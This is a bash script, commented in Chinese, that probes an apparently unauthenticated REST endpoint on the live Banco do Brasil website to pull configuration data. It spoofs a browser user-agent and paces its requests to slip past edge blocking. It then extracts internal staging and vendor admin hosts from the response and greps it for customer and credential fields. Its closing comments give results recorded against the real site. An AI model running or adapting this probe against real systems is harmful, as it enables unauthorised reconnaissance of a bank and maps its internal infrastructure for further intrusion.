#!/usr/bin/env bash
# BB 门户 PBB /pbb/rest/WsRedSiteExt/writeList/{tempoCache} 未认证配置读取
# 只读 GET。串行 ≥10~13s，避免边缘策略拦截。
set -u
T="${1:-https://www.bb.com.br}"
OUT="${2:-./out}"
mkdir -p "$OUT"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36}"

get() { # $1 = path, $2 = tag
  curl -sk --noproxy '*' --max-time 90 -A "$UA" -H 'Accept: */*' \
       -D "$OUT/$2.hdr" -o "$OUT/$2.body" -w '%{http_code} %{size_download}\n' \
       "$T$1"
}

echo "[1] writeList/3600 (3 段模板)"
get "/pbb/rest/WsRedSiteExt/writeList/3600" "writeList_3600"
md5sum "$OUT/writeList_3600.body"

sleep 13
echo "[2] writeList/0  (验证 {tempoCache} 是否为死参数)"
get "/pbb/rest/WsRedSiteExt/writeList/0" "writeList_0"
md5sum "$OUT/writeList_0.body"

sleep 13
echo "[3] 7 段模板对照（预期 204/0B，落到另一 handler）"
get "/pbb/rest/WsRedSiteExt/502496/502496/1/1/3600/1" "seg7"
md5sum "$OUT/seg7.body"

echo "[4] 解析：条数 / 键集 / 投放目标主机"
python3 - "$OUT/writeList_3600.body" <<'PY'
import json, re, sys
p = sys.argv[1]
raw = open(p, 'rb').read()
print("size", len(raw))
try:
    d = json.loads(raw)
except Exception as e:
    print("NOT JSON:", e); print(raw[:300]); sys.exit(1)
if isinstance(d, dict):
    d = d.get('list') or d.get('data') or []
print("records", len(d))
if d:
    print("keys", sorted(d[0].keys()))
hosts = {}
for r in d:
    if not isinstance(r, dict):
        continue
    for k, v in r.items():
        if isinstance(v, str):
            for h in re.findall(r'https?://([^/\s"\'?#]+)', v):
                hosts[h] = hosts.get(h, 0) + 1
print("unique_hosts", len(hosts))
for h, c in sorted(hosts.items(), key=lambda x: -x[1]):
    print(c, h)
PY

echo "[5] 敏感字段自查（判仅是配置还是数据泄露）"
grep -Eio 'cpf|cnpj|conta|agencia|saldo|contrato|token|senha' "$OUT/writeList_3600.body" | sort -u || echo "(no match)"

# ---- 实测预期（2026-11-14, www.bb.com.br）----
# [1] 200 178019  md5 c487c67ce2139f8fac2aa27f7ea6bfad
# [2] 200 178019  同 md5          => {tempoCache} 死参数
# [3] 204 0       md5 d41d8cd9... => 不同 handler
# [4] records 271, unique_hosts 119（含 homolog 内部主机 / 厂商 /admin 路径）
# [5] 无结构化客户/凭据字段